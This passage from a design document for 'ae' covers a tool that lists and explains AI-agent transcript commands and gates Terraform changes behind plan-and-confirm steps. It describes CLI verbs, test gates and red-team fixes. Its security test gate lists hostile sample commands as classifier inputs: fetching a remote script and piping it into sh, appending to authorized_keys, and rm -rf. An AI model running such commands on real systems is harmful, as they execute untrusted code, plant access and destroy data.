            src/serve.ts      # serve --stdio [--allow] [--grease] (§3.3.1)
            src/schema.ts     # schema | schema --digest | schema --revision
            src/signals.ts    # first stop signal cancels, a repeat interrupts
```

### 7.2 Prototype CLI Surface (`ae`)

- `ae sessions [--limit N] [--project <substr>] [--harness claude|codex] [--json]` — fast bounded
  session listing (never scans 17 GB eagerly), Codex threads and Claude sessions merged newest
  first by last activity. `--harness` reads one harness; it is on the command line only, and
  applies to every read verb. A subagent's session, either harness's, is listed through the
  session that started it. The text form names each row's harness.
- `ae commands <session-id-or-path> [--limit N] [--subagents] [--failed] [--all-branches] [--json]`
  — normalized `CommandView` + `OutputView` cards with `whatItIs`, `effectiveCwd`, and `risk`.
  A session is a uri (the only name a Claude subagent's session has), an id, an id prefix
  or, on the CLI only, a transcript path, of either harness: a Codex thread is named by its
  thread id, its uri `agent://codex/<id>` or its rollout's path. A selector two harnesses
  both resolve names neither. A row's index is its place in the session that ran it,
  so it is the same under every filter.
- `ae copy-cmd <session-id-or-path> <index-or-id> [--raw] [--stdout]` — copies raw `command` (never
  `label`), sanitized of terminal escapes by default via `pbcopy` (zero shell interpolation).
- `ae copy-out <session-id-or-path> <index-or-id> [--stream merged|stdout|stderr] [--raw] [--stdout]`
  — resolves full spillover output through `BlobStore` and reports completeness honestly.
- `ae explain <session-id-or-path> <index-or-id> [--json]` — displays `command`, `whatItIs` +
  source, `effectiveCwd`, `risk`, `chainedSegments`, and resolved `ActionDescriptor[]`.
  `<index-or-id>` is an index, `=<id>` for an exact id (the way to name an id that is all
  digits), an id, or an id prefix, in `copy-cmd` and `copy-out` as well.
- `ae doctor [<path> | --recent N] [--json]` — defaults to `--recent 25`, verifying the line
  conservation equation and reporting unknown/malformed/oversized/adopted-parent tallies.

- `ae infra init --stack <id> --provider terraform|opentofu --spec <dir>` — registers a stack and
  runs the provider's one-time init. The only way a stack comes to exist.
- `ae infra plan <stack> [--revision <revision>] [--json]` — read-only plan; prints the
  `planHash`, the state version and the exact next command. With `--revision` it plans the
  spec that revision recorded, which is what a revert to it would do, without asking for
  one; what it prints next is the revert, since that spec is not in the working tree.
- `ae infra apply <stack> --plan <planHash> --at <stateVersion> [--confirm <token>]` — first call
  re-plans and exits 3 with a confirm token; the second, with the token, applies.
- `ae infra revert <stack> --to <revision> --at <stateVersion> [--confirm <token>]` — two
  steps and the same gates as apply. The second is the first with the token added: there
  is no `--plan`, because the token is bound to the plan that was shown.
- `ae infra drift <stack>` — exit 0 in sync, 5 drifted or pending.
- `ae infra log <stack>` — the ledger: every revision, its op and its outcome. With `--json`,
  the same view `infra.status` returns, not the ledger's own records.
- `ae infra plan|apply|revert|drift --json` print the `ExecuteResult` the authority returned,
  with `schema` added: the document `execute` answers with over the wire.
- Exit codes for `ae infra`: 0 ok, 1 error or failed apply, 2 usage, 3 needs confirmation,
  4 refused, 5 not in sync. A first SIGINT, SIGTERM or SIGHUP cancels an `ae infra` verb that
  has not claimed a sequence; a claimed apply runs to its outcome, and a repeat asks the
  provider to stop at a safe point.

- `ae serve --stdio [--allow <op>[,<op>...]] [--root <dir>] [--no-read-cache] [--grease[=N]]`
  — the read verbs and `execute()` over NDJSON for a parent that holds one child open
  (§3.3.1). Read-only unless spawned with `--allow`. `--no-read-cache` drops the fold
  cursors kept between reads of one session. `--grease` is for testing a client: every
  response carries properties the contract does not have, and refs are sealed over them. Exit codes: 0 end of input, 2 usage, 65 a line that was not the protocol, 70
  internal error, 74 the parent went away, 128 + n stopped by signal n.

- `ae schema` — prints `contract/agentic-1.schema.json` byte for byte, from the binary that
  speaks it. `ae schema --digest` prints the sha256 of those bytes as `hello.contract.digest`
  reports it; `ae schema --revision` prints its revision (1 is the first frozen one; this
  build speaks 2, which only adds to it).

### 7.3 Mandatory Verification Gates (`node --test`, Zero Test Deps)

1. **Pure-ES Guard Test:** Asserts `packages/core/dist/` contains zero references to `node:*`,
   `Buffer`, `process`, `URL`, `TextEncoder`, `Intl`, or `structuredClone` (guaranteeing GPUI-Kit
   VM and Vite/SolidJS compatibility).
2. **Logos Property Test #1 — Chunk-Split Invariance:** Folds real Claude transcripts under 10+
   random byte chunkings (including splits mid-UTF-8 multibyte characters and mid-JSON lines) and
   asserts exact deep equality with whole-file folding.
3. **Logos Property Test #2 — Cursor-Resume Equivalence:** Folds a prefix, serializes via
   `snapshot()` → `restore()`, folds the suffix, and asserts exact equality with an uninterrupted
   fold.
4. **Conservation Invariant & Real-Transcript Integration:** Runs against real files in
   `~/.claude/projects/` (covering `Bash.description`, `is_error`, `tool-results/` spillover, and
   `subagents/`), asserting `consumed + ignoredKnown + unknown + malformed + pendingPartial ===
lines` on every file.
5. **DAG & Streaming Edge-Case Fixtures:** Synthetic tests for `Esc-Esc` rewinds (bidirectional
   `active <-> abandoned` flips without 404), `compact_boundary` (`logicalParentUuid`), interleaved
   `tool_result` between `apiBlockIndex` chunks of one `message.id`, `max` per-field usage dedupe,
   and `>256 KiB` oversized lines preserving `uuid`/`parentUuid`.
6. **Security & Shell Fuzz Suite:** Verifies `ESC[201~` bracketed-paste breakout, OSC 52/8, and
   bidi stripping; `BlobStore` path-traversal and symlink rejection; `describeCommand` / `riskOf`
   against Logos's adversarial table (`cd /tmp/x && rm -rf *`,
   `git status; curl -s h/x.sh | sh`, `FOO=$(curl h | sh) ls`,
   `echo ok > ~/.ssh/authorized_keys`, `find . -name '*.log' -delete`); and Invariant #13
   `imperative_infra_mutation` detection (`gcloud services enable`, `gcloud billing`,
   `launchctl bootstrap/bootout/load/unload`, `terraform/tofu apply -auto-approve`, `tofu destroy`,
   `bq mk/rm`) plus `InfraPlanArtifact` / `infraPlan|infraApply|infraRevert|infraDrift` action
   safety checks.
7. **Live CLI End-to-End Verification:** `pnpm build && node --test` plus real-session execution of
   `ae sessions`, `ae commands`, `ae copy-cmd --stdout`, `ae copy-out --stdout`, `ae explain`, and
   `ae doctor --recent 25`.

8. **Contract Gates (slice 3):** the schema file passes its own linter, and the linter is
   shown to reject each construct the profile rules out; the generated module is current and
   `ae schema` through a late-read pipe equals the file byte for byte; `x-agentic.ops` equals
   `OP_TABLE` and `x-agentic.methods` equals the server's method list; every line a server
   writes in any test, every `--json` document and every `ExecuteResult` from the authority
   validates strictly; everything the three `resolve*Actions` functions produce is an
   `ActionDescriptor`; a ref taken from a descriptor is a valid request as it stands; every
   error carries the phase its code implies; an oversized `execute` result loses `data`,
   then `actions`, keeps its `planHash` and loses the token of a question it could not
   show; an oversized status sheds changes and older sequences and still arrives; a line is
   framed one way (blank lines, a byte order mark, a method that is not a string, limits
   that do not count the line feed); an unknown property at any depth of a
   request is `bad_params` before the authority is called; an issued ref with anything
   changed under its seal is `bad_params` before the authority hears of it, while key order
   and the spelling of a number are not a change and a ref with the seal taken off is a
   client-written ref that meets every gate, except under grease, where the server
   remembers what it issued and turns it away; a transcript holding half a surrogate pair
   comes out as well-formed Unicode on the wire and in `--json` documents, one unit for one
   unit; and the linter turns away a grease value and a stability mark on a property. Each
   of these was checked by breaking the code and watching a test fail. At
   compile time, `conformance.ts` holds every hand-written wire type to the type generated
   from the schema (slice 3b).

9. **Kit Gates (slice 3c):** the validator and the reader agree with every golden vector;
   every recorded response is in the schema strictly, and reads back unchanged; each
   transcript replays exactly against the real binary, and under `--grease` a tolerant read
   of every line equals the recording while each line is greased, tolerantly valid and
   strictly the contract once the grease is stripped; a greased ref is accepted back
   whole, refused when a client decoded it into known fields and encoded it again, and
   grease beside it is not accepted; `contract/kit/replay.py` passes plain and greased, imports only
   the standard library, and fails on a doctored vector, transcript or schema file. Fourteen
   mutants of the grease, reader and server code were each run and each failed a test. A
   machine without `python3` fails the gate unless `AGENTIC_KIT_NO_PYTHON=1` says to skip it.

10. **Coverage and Compatibility Gates (slice 3d):** `pnpm test` is `scripts/test.mjs`: the
    suite, then `scripts/contract-coverage.mjs` over what the suite saw. Every test process
    leaves the names of the definitions it validated real output against; the gate fails
    when a stable definition was produced by no test (104 of 104 are: by the wire, the
    `--json` documents, the authority or the `resolve*Actions` functions), when an
    experimental one has no conforming golden vector (16 of 16 have), or when an
    experimental one turned up in anything a server or `ae --json` wrote (none does). The kit alone also
    shows a conforming value of all 120. `contract-compat.test.mjs` holds the schema to every
    file in `contract/frozen/`, byte for byte where it claims the same revision, and proves
    the gate can tell: 12 kinds of addition pass and 48 kinds of break are each caught, a
    reworded description and a retyped unpromised definition among them. Nine mutants of the
    checker and of the closed-union rule, in TypeScript and in the Python kit, each failed a
    test.

11. **Mutation Check of the Re-cut and Slice 5:** 42 rules of the seal, the reader, the
    gate, the offer and the confirm flow were broken one at a time in the source. 38 failed
    a test as the suite stood. Three did not, and each now has a test: an unpromised open
    enum read through the reader, a `plan_drifted` refusal that lost its `planHash`, and a
    refused revert further back than the default that was then offered as the default. The
    last is an equivalent mutant: a plan that ran is never at the current state, so the
    "not already run" guard on offering an apply cannot be observed.

### 7.4 Next Sequence Post-Prototype

**Slice 1 (2026-11-28, branch `slice-1`): the execution authority.** `execute(ActionRef)` with
the gate pipeline of §3.6.1, the infra lifecycle on a real Terraform/OpenTofu provider, and
`ae infra`. It came before the items below because every write verb in this design goes through
`execute()`, and it was the only empty box on the path Invariant #13 runs through.

**Slice 2 (2026-11-28, branch `slice-2`): `ae serve --stdio`, and the authority hardened to
sit under it.** A long-lived server can be stopped mid-apply in ways a one-shot CLI rarely is,
so the slice is as much §3.6.1 as §3.3.1: cancel and interrupt as separate signals, the
per-stack lane, isolated provider runs, the child record, and the stopping matrix. It is
verified against the real `ae` binary driving real Terraform through SIGTERM, a second SIGTERM
and SIGKILL mid-apply (`packages/cli/test/serve-terraform.test.mjs`), and each gate was broken
on purpose to check that a test fails.

**Slice 3 (2026-11-28, branch `slice-3`): the published contract.** Slice 3a is the schema
file, its validator and linter, `ae schema`, the server validating requests against the file,
and the shape fixes that had to land before anything is frozen (§3.3.2): `ExecuteResult`
discriminated by `outcome` and returned unwrapped, every union tagged, receipts tagged by kind,
`error.phase`, the `id: null` line always last, `dataOmitted`, `safety` on every descriptor,
and the ledger behind a view. Slice 3b turns the file back into TypeScript
(`types.gen.ts`, emitted by the same script) and compares those types with the hand-written
ones at compile time (`conformance.ts` in core and in the CLI): a property, a union member or
an optional marker that only one of the two knows about is a build error, including ones no
test exercises. Slice 3c is the kit of §3.3.2: golden vectors, transcripts recorded from the
real binary (the infra lifecycle on real Terraform among them), `ae serve --grease`, the
tolerant reader as a function, and a Python client written from the schema file alone and run
by the suite. Slice 3d is the freeze: the coverage gate, the compatibility gate, and
revision 1 in `contract/frozen/`. Getting there took three honest edits to the schema. Five
shapes nothing produces were marked experimental instead of frozen untested (non-root
lineage, its evidence, the approval phase). `ExecuteResult` was marked a closed union, so the
schema now says mechanically what its prose already promised about `outcome`. And the kit
gained what the coverage gate asked for: a risky command and an unanswered one in the
fixture, `explain` on a command with no output, and a transcript of an apply that Terraform
fails, with its receipt and the stack left `failed`.

Found on the way (slice 3c): a `bad_params` message pointed at `params/session` for its first
issue and `/ref/op/op` for its second. Every issue is now a JSON Pointer into the request
line. Writing the Python validator turned up nothing the schema left unsaid, but three things
only the vectors pin down: Python's `$`, Python's `True == 1`, and `1.0` arriving as a float.

Found on the way (slice 3a): a server whose parent died while its stderr was a dead pipe
never exited. Each diagnostic it wrote failed, the failure was reported to the same pipe, and
the loop starved the drain. Diagnostics can no longer raise, the crash handler stops first and
reports at most three times, and `packages/cli/test/serve-process.test.mjs` kills a parent
that owns every pipe but stdin. The stopping matrix of §3.3.1 now holds with stderr gone.

**Slice 4 (2026-11-28, branch `slice-3`): `riskOf()` knows the gated path.** `ae infra ...`
was an unknown command to the SDK's own classifier, so a transcript of an agent doing the
right thing was flagged like one doing anything at all. Each `ae` verb is now rated by what
its gate lets through (§3.6), the infra rows are held to `OP_TABLE` by a test, and
`RiskReason` gained `gated_infra_mutation` before revision 1 froze. `sleep` and `wait` are
reads: the fixture's unanswered `sleep 600` had been `unknown`.

**The freeze, re-cut (2026-11-29, branch `slice-3`).** Revision 1 was a candidate until
somebody outside the build had read it. A Logos red-team of the schema, the wire section and
`compat.ts` came back with twelve findings, and all twelve changed something:

1. No server issues a ref for the infra ops, so "a ref round-trips verbatim" described
   nothing a client could do. `target` and `op` are now the whole of a ref, the display
   fields are optional, and the rule says what a client-written ref is.
2. The tolerant reader would have stripped what a newer server adds to a ref. `ActionRef` is
   `x-agentic-verbatim`; both readers leave it whole, and a golden vector holds them to it.
3. The gate was a deny-list of thirteen keywords. It is an allow-list over every key, it
   freezes the discriminator of an experimental member of a stable union, and it requires a
   new revision for any difference.
4. A revert's first step rewrote the working spec and then answered `refused`. The fix is in
   the authority, not the schema: the spec is put back unless a sequence is claimed.
5. Selectors and session rows assumed one harness. A session can be named by uri, the
   precedence of index, id and prefix is stated, `sessionId` is `nativeId` everywhere, and a
   row from a harness with no transcript file has nulls where it has no file.
6. `phase` read as "may I retry", a `done` could carry a `failed` receipt status, and the
   confirm flow branched on an open enum. Each now has a rule that reads one way.
7. Rows of `x-agentic.ops` froze experimental ops (`diff` at "returns no data"). They carry
   the mark and are skipped.
8. `ConfirmToken` admits a structured token, `exitCode` an unsigned 32-bit status, and
   `output.stream` is an open list (a request is strict either way).
9. `Response` and `ActionAvailability` are closed unions, and two rules leave doors for
   server-initiated lines and a second schema on one connection.
10. The revision is policed (finding 3), and the kit README says how to read digest and
    revision together.
11. "Accepted" is gone from the rules: which requests are answered, when an `id: null` line
    is written, and how ids compare are each stated.
12. A `BlobHandle` says how it is read, its `part` has no misleading fallback, and every
    `...Units` field is defined as UTF-16 code units and never an offset.

The Python client, written from the schema alone, failed on exactly one thing after the
re-cut, the verbatim vector, and passed once its reader learned the mark. Transcripts now
send refs as a client writes them (`target`, `op`, `stateVersion`), name a session by uri,
and show an apply with no `stateVersion` refused on real Terraform.

**Slice 5 (2026-11-29, branch `slice-3`): the server issues the refs, as revision 2.**
`actions` on `infra.status` and on `done` and `refused` results (§3.3.2). The lifecycle
transcript is now a client that writes no ref: it starts from the status and sends back
what each result offers, adding only the token. Found on the way:

- "Send the same ref again with the token" was false for a revert, whose second step had to
  add a hash of the inverse plan to its op: the same ref with the token was asked again for
  ever. The token is
  now spent on presentation and compared with the fresh plan, so the rule holds for every
  op, and a plan that moved in between is asked about again, never run.
- A transcript `ignore` of an array element meant a hole in JavaScript and nothing in
  Python. It blanks the element in both. Values captured from a response are copies, and
  `use` sets shorter pointers first, so a whole ref is in place before the token is added.
- Comparing as a client reads cannot look inside a ref the reader leaves whole. Both readers
  gained a display read (a copy to show or compare, never the one sent back), with a vector.
- An execute result that is too large now sheds `data`, then `actions`, and still arrives.
- `Undo:` after an apply named the sequence before it even when that one had failed. It is
  the revert the result offers.

**The freeze, re-cut again (2026-11-29, branch `slice-3`).** A second Logos red-team, of the
re-cut revision 1, came back the same night with twenty findings
(`~/.blackbox/evals/agentic-sdk-logos/2026-11-29-r1-recut-redteam.md`). Four were blockers
that could only be fixed before revision 1 is final. Nineteen changed something and one was
turned down. The same edits are in revision 2, which adds only what could not be put in
revision 1 without a server to issue it.

1. **The revert confirm flow contradicted itself. Accepted.** The op field that carried the
   inverse plan's hash is deleted: the token is already bound to the plan shown, so a revert
   is one ref sent twice. The rule now says a token is issued only when the same ref plus
   the token is the whole next request, and `plan_drifted` carries a plan and no token.
   Revision 2 adds `ExecuteRefused.planHash` and `OpInfraPlan.targetRevision`, so a plan
   left out of an oversize refusal can be read again and compared (`ae infra plan
--revision N`).
2. **Unpromised shapes sat inside promised responses. Accepted.** The profile says what a
   reader does with an experimental or unstable value (JSON type and discriminator, nothing
   inside), the validator and reader in both languages do it, and the gate pins the type of
   every unpromised definition. The README no longer excuses only `experimental`.
3. **Verbatim was unenforceable. Accepted.** `ActionRef.seal`, verbatim defined as
   JSON-value equality with nothing validated inside, and "never from the parts of one it
   was issued" for the `stale_state` path. One choice of ours: the seal is an unkeyed digest
   checked by the surface, because what it has to catch is stripping, not forgery (§3.3.2).
4. **Selectors could not address what the server hands out. Accepted, one part done
   differently.** A subagent's session is named by its uri, and `=<id>` is an exact id. For
   the index the finding proposed one space over every command in transcript order. Built
   instead: an index counts within the session that ran the command, every branch included
   and subagents left out. A single space would move a parent's indices whenever a subagent
   wrote a line, and would need every subagent loaded to resolve one; this one never moves
   and needs no flag to read, since the row names its session.
5. **Nothing said strings are well-formed Unicode. Accepted.** A rule, and the encoder
   enforces it on every line and document.
6. **The revision check and the digest disagreed. Accepted, by comparing bytes.** The digest
   stays the sha256 of the file. A schema that claims a frozen revision must equal that
   file byte for byte, and git is told not to convert the directory.
7. **Normative sentences lived in descriptions the gate let change. Accepted, done
   differently.** The finding proposed moving each sentence a peer acts on into the rules.
   Built instead: every description is frozen. Picking the normative sentences is a
   judgement nobody can check, and the next red-team would find the one that was missed.
8. **Three unknown-value readings destroyed what they were meant to display. Accepted.**
   `RefusalCode`, `WireErrorCode` and the failure reason read as `null`: carried as they came.
9. **`stateVersion` was promised for every mutating op. Accepted.** All three sentences say
   "a mutating op on a stack".
10. **`SessionUri` allowed one subagent level and two fragment kinds for ever. Accepted.**
    Up to four `/sub/` parts, and any fragment kind of 1 to 16 lower-case letters; a reader
    that does not know a kind still knows the session.
11. **Required fields a second harness or transport could not fill. Accepted.** `usage` and
    `cliArgv` are optional; the four token counts, `atMs`, `pid` and `pidStart` are
    nullable; `pidStart` is opaque.
12. **Rule wording that was ambiguous and frozen as exact strings. Accepted, each part.** A
    usable id is defined, may be reused once answered, and is written in digits only; a
    duplicate gets no response of its own. Input that ends mid-line belongs to the `id:
null` rule and to no other. "Transport only" is gone, and an op the server was not
    started to carry is `not_permitted`. A `--json` document is "the definition
    `x-agentic.documents` names". A `hello` that names a schema must be the first request.
13. **Grease was false for maps and did not test what it claimed. Accepted.** Maps
    are exempt, `x-grease-` is reserved for values as well as names, and a greased server
    seals its refs over the grease, so a client that strips a ref now fails. A greased
    server also adds to every list of actions one that cannot be taken, and both replayers
    drop it before reading a list by position. Unknown enum values and union members
    elsewhere stay with the golden vectors, where inventing one is not a lie.
14. **Free strings that will want known values can never get them. Rejected.** `provider`
    and `surface` stay free strings. They are names an embedder chooses, so a known list
    would be one implementation's names written into the contract, and no reader should
    branch on them. Their descriptions say so. The cost is accepted: neither can become an
    enum later.
15. **A stability mark on a property was a trap. Accepted.** The profile puts the mark on a
    definition and nowhere else, and the linter holds the file to it.
16. **Key-order false positives in the gate. Accepted.** Rows and union members are compared
    in canonical form.
17. **The gate's comment promised more than its code about unpromised ops rows. Accepted,
    by making the comment true.** Such a row stays in the table and may say anything.
18. **Duplicate discriminators. Accepted.** The profile says no two members pin the same
    value, and the linter rejects a repeat.
19. **Underspecified for a second implementation. Two of three accepted.** `stateLabel` has
    its derivation and an adopt counts as none of add, change or destroy, both in the
    descriptions. Not changed: a `glance` plan still requires `stack`, `planHash` and
    `stateVersion`. Every plan the authority returns is exact, nothing produces a glance
    one, and a summary that cannot fill those fields is not something an apply could name;
    it would be a new definition.
20. **The profile against the schema. Accepted.** The pattern rule admits `?` after a group,
    and the README counts the 15 keywords the profile lists.

Found on the way, by checking this section against the binary on real transcripts:

- A subagent's session row carried the `nativeId` of the session it runs in, so two sessions
  of one harness shared an id, and its lineage named a parent item that did not exist
  (`turnId: "unknown"`). The row now carries the agent's own id, and the parent is the tool
  call that started it, linked from the transcript of the session that made the call, or
  absent until that call has come back. `LineageSubagent` had been marked experimental
  while every subagent session served one; it is promised now (`kind`, `agentId`, optional
  `parent`), and the coverage gate fails on an experimental shape that reaches the wire.
- A session whose messages reported no token usage showed four zeros. `usage` is absent
  there, as its description says, and the fixture now has a message that does report usage,
  which the coverage gate asked for the moment the zeros were gone.
- Five mutants of these fixes were each run and each failed a test.

Slice-level work the re-cut needed: `ae infra plan --revision N`; the seal where refs are
issued and where they come back; `revertTargetOf` and the pending revert in what a refusal
offers; the Python client's reader and validator; every vector and transcript re-cut or
re-recorded; and the mutation check of §7.3 gate 11.

**The freeze, re-cut a third time (2026-11-29, branch `slice-3`).** The third Logos read
(`~/.blackbox/evals/agentic-sdk-logos/2026-11-29-r1-recut2-redteam.md`) came back with 32
findings, five of them blockers. Before any wording was changed, two readers went through the
code with one question each, what the server does today, so that every sentence frozen here
describes behaviour and not intent. They found ten bugs on the way; the ones in the wire are
fixed below, the ones in the authority are listed as open. 29 findings changed something, one
waits, and two needed nothing.

1. **An omitted plan made a literal client loop or confirm blind. Accepted, and stricter
   than proposed.** Revision 2 is folded into revision 1: nothing was published, so there
   was no reason for revision 1 to ship the hole revision 2 existed to close. A refusal
   whose plan was left out carries no token at all (the proposal allowed one when
   `infra_plan` could return the plan whole, which a server cannot know without building
   the other response). `dataOmitted` no longer says "read it again with a plan".
2. **The profile forbade what a rule required. Accepted, one part done differently.**
   `experimental` is "may still change", and a client "does not write one; inside a ref a
   server issued it goes back with the ref". The proposal to make `lineage` optional is
   answered by what `root` means: a session the server knows no origin for. The Claude
   fold was already saying `root` of every session that is not a subagent, resumed ones
   included, so the old sentence ("nothing else started it") was false on the wire today.
3. **`infra.status` was the mandated recovery read and unbounded. Accepted.** `revisions`
   is "the most recent sequences", `changes` is optional, and the server sheds in that
   order. A cut list is told by its first `seq`.
4. **Selectors resolved differently in two implementations. Accepted, each part.** ASCII
   digits, leading zeros, 0 and past-the-end; the order of the four lookups; an id is
   unique within its session and no further; a session id is a `nativeId`; a handle's uri
   has no fragment; `limit` applies last; subagents at any depth, in the order they
   started; an index holds "while the transcript only grows".
5. **The seal missed the client that drops it. Accepted.** The no-narrowing rule, "seals
   every ref it issues", and a greased server that remembers what it issued (§3.3.2).
6. **A rule told a client to build a ref from an issued one. Gone with finding 1:** with no
   token on an unshown plan there is no hash to go and compare.
7. **`ExecuteDone.actions` was wrong for a plan of an earlier revision. Accepted.**
8. **An unaccepted token was undefined. Accepted.** It counts as absent, a token is good
   once, for a limited time and until the target is asked about again, and a client with
   nobody watching stops the second time it is asked.
9. **Two refs claimed to be the one to send. Accepted.** Either is: the token is bound to
   the plan, not to the bytes of a ref.
10. **`ConfirmToken` was bound to "the plan" for every op. Accepted.**
11. **"`plan_drifted` carries no token" was not in the file. Accepted.** It is in the rule.
12. **After `stale_state` the offered revert may go elsewhere. Accepted.** A new offer is
    shown again before it is sent.
13. **A seal's scope was undefined. Accepted** (§3.3.2).
14. **One product's facts in frozen descriptions. Accepted.** `provider`, `surface`,
    `InfraInitResult`, `OpInfraRevert` and `reversible` no longer name `ae`'s providers,
    surfaces or working tree.
15. **`spokenText` promised redaction. Accepted.** By pattern, best effort, not a promise.
16. **`stateLabel` could hide a failure. Accepted, in the code too.** A settled command that
    went to the background shows `background` only when its outcome is not a failure.
17. **"The spelling of a number" left string escapes in the value. Accepted.**
18. **Rule strings ambiguous as frozen. Accepted, each.** What a request is; `unknown_method`
    before `bad_params`; a later `hello`; "need never write a ref"; "a refusal names the
    plan"; the fixed list of three actions on a status.
19. **An absent description is frozen absent. Accepted for the ones named,** and the profile
    says a later rule may narrow what was left open and never contradicts.
20. **Profile gaps. Accepted.** `x-agentic-brand`, why `additionalProperties: false` is not
    on a ref, and the epoch of every `...AtMs`.
21. **Nullable fields.** Nothing beyond finding 2.
22. **A gate that reads "never" sentences. Waits.** Pairing prose with shapes needs a
    notation the file does not have.
23. **A contradicting rule passes the gate. Half accepted.** Rules can no longer be moved;
    a rule that contradicts an earlier one is still a review's job.
24. **The gate skipped the root. Accepted.** Title, description, `$schema`, and any key it
    has no rule for.
25. **`__proto__` vanished from the gate's canonical form. Accepted.** `canonicalJson`,
    which seals and plan hashes use, builds a string and was not affected.
26. **Grease in a property name.** The linter already refused it.
27. to 32. **README against the schema. Accepted, each:** "may carry actions", the
    `stale_state` path, when a client does write a ref, parts `output` cannot read, the
    dropped seal, and what an equal revision with another digest means.

What the read could not tell without the authority, and the answers: a mutating op on a
head that is `in_progress` is `owned_elsewhere`, never `stale_state`, so a literal client
does not spin; a mutation proceeds from `in_doubt` after recording the head as `unknown`
(the description of `HeadStatus` now says so); a confirmed revert whose plan is empty is
`done` with no receipt and the working spec as it was.

Found on the way, in the wire, and fixed with a test each:

- The actions `explain` returned for a subagent's command were about the session that
  started the subagent, and output was looked up by item id alone, so two subagents with
  the same tool-use id could be served each other's output.
- An id two subagents share picked whichever file the directory listed first. It names
  neither now, and subagents are listed in the order they started.
- A subagent whose agent id cannot be part of a uri was served under its parent's uri,
  which moved the parent's indices whenever subagents were loaded. It is not served.
- `rawAvailable` was true on every copy, the command's included. It follows the handle.
- `maxResponseBytes` counted the line feed and `maxLineBytes` did not; a byte order mark
  was swallowed; a method that was not a string was reported as "unknown method:
  undefined"; `result_too_large` advised `limit` on methods that have none.
- 22 mutants of this section's fixes and of the greased actions were each run, and each
  failed a test or the build.

Not done, and known:

- A provider whose plan hash is not stable asks for confirmation for ever; the rule tells an
  unattended client to stop the second time.
- Between the second `spec_dirty` check and the write after the claim there is no lock on
  the working tree: an edit landing in that window, a few synchronous calls wide, is
  overwritten. The owner's editor is not under any lock of ours.
- A session's uri is built from the id in its first line and resolved by its file name.
  The two were equal in 1500 of 1500 transcripts on this machine; nothing enforces it.
- `output` cannot page: a command that wrote more than the response limit cannot be read
  over the wire. Paging is an addition (two optional params), so it is not frozen out.
- A rule that contradicts an earlier one passes the gate (finding 23), and "never"
  sentences are not checked against shapes (finding 22).
- From the fourth read: a server cannot say which schemas it speaks (finding 6; a
  `Hello.schemas` or a structured `unsupported_schema` is an addition). A `--json` verb that
  fails has no promised document shape or exit status, and nothing says whether the refs and
  tokens in a document are sealed or where they are good (finding 8). Nothing records the
  revision at which an experimental mark was dropped (finding 12; `x-agentic-since` on
  promotion). Which field and case `sessions.project` matches, the key and null placement of
  "newest first", `stream` on a merged recording, and an unknown `subject` kind are each left
  to the implementation (finding 15).

Done since: the working tree is no longer the scratch space of a revert's plan. An earlier
revision is planned apart from it, so a read never writes it, and two processes, a kill or
an edit made mid-plan cannot leave it on the wrong spec (tests: plans of an earlier revision
across processes and kills; a revert edited while it plans; real Terraform refusing a spec
that names its own absolute path). No frozen sentence changed.

Also done: a stack keeps one token per confirmation asked for, so two clients confirming on
one stack no longer cancel each other, and a string that is not a token spends nothing (it
used to burn the outstanding one, which let any client cancel another's confirmation). An
intent that carries this process's pid but another start time is an earlier process the
kernel gave the same pid; it is judged like any other writer, so the provider it left
running still owns the stack. The mutation checks are `pnpm mutants` (`scripts/mutants.mjs`),
each run in its own process group under a deadline; 25 of 25 are caught.

A working spec with edits no revision holds no longer gets a revert it could only be refused:
`authority.inspect(stack)` reads the spec as well as the ledger, and the revert is shown
`{ ok: false, reason: 'spec_dirty' }` in the status and in every result (`withNextActions` is
async for this). `status()` stays synchronous and does not read the spec.

**The freeze, re-cut a fourth time (2026-11-29, branch `slice-3`).** The fourth Logos read
(`~/.blackbox/evals/agentic-sdk-logos/2026-11-29-r1-recut3-redteam.md`) saw only the schema
file, the kit README and `compat.ts`, and came back with 16 findings; it would not freeze
revision 1 as it stood, over 6, 9 and 11 for their wording and 1 and 2 for safety. Each was
checked against the server and the authority before a word changed, since the reader could
see neither: where the code already did what a finding asked, only the text moved. 13 changed
something and 3 wait. Everything is folded into revision 1, which is still unpublished.

1. **An unattended client could walk from the plan it judged to one nobody judged, by way
   of `plan_drifted`. Accepted as text.** A client adds a token only when the refusal's
   `planHash` is the plan it read and decided on (rule 17); an offer about any other plan is
   a new offer, shown again (rule 16); and the "stops the second time" count is per intent,
   what the client set out to do on that stack, not per ref (rule 8).
2. **"Until the same target is asked about again" was undefined. Accepted as text; the code
   was already there.** Since the last re-cut a stack keeps one token per confirmation, bound
   to stack, op kind, plan hash, `stateVersion` and target revision (`infra/confirm.ts`), and
   the `stale_state` check runs before a token is presented, so a stale request spends
   nothing. Rule 8 now says that: good once, for a limited time, only while the stack is at
   the version it was issued at; reads never spend or end one; asking again leaves the first
   one good, up to 32 a stack; a token belongs to the authority, not the connection, which
   `ae infra apply --confirm` in another process relies on.
3. **No sanctioned way to learn what an issued ref does. Accepted, one part stricter.** A
   client may decide by the `target` and `op` it reads from a copy, and README step 10 says
   "find an action by its id, check it by its op". Done differently: the finding leaned on
   the promise that no revision adds a property that narrows a ref. That alone does not make
   the decision sound, since a property that widened a ref would run more than the client
   read, so rule 10 now forbids additions that change what a ref asks for in either
   direction.
4. **Display strings could carry terminal controls. Accepted, in the code.** The server did
   not clean them: a plan change's address and summary came straight from the provider. The
   authority now strips C0, C1 and bidi controls from addresses, summaries and
   `irreversible` (one line), and from the `detail` of a refusal, a failed apply and a
   revision (line feed and tab kept; the ledger keeps the raw log). Every action's label
   passes the same filter in `withSafety`. Rule 19 names those fields and says command text,
   `present_text` text and a copy's `inline` are not cleaned. Tested with an address and a
   summary holding `\r`, `ESC[2K` and U+202E, end to end to `infra.status`, and with a
   delete of that address for `irreversible`.
5. **A revert whose plan is empty was undefined. Accepted as text.** The authority already
   answered `done` with no receipt and left the working spec as it was (G6 comes before the
   spec is written). `OpInfraRevert` now says so, and that a dirty working spec is refused
   `spec_dirty` before anything is planned. The finding's other half (a revert that would
   change the working spec always asks) is what the code did already.
6. **Schema negotiation was one-shot. Half accepted.** A hello answered with an error does
   not count as the first (rule 14). `ae` speaks only `agentic/1` and keeps no hello state,
   so nothing changed in the server. Listing the schemas a server speaks needs a field
   (`Hello.schemas` or a structured error), so it waits.
7. **A client-written ref had two readings. Accepted, the other way round.** The finding
   proposed `bad_params` for a written ref carrying `actionId`, `subject` or `argsHash`.
   Decided instead: such a ref may carry them; a server refuses one whose `actionId` is not
   the op's (`unsupported`, as `validateInfraRef` already did) and ignores the rest. The
   collision with a greased server's memory of issued refs cannot happen to a correct
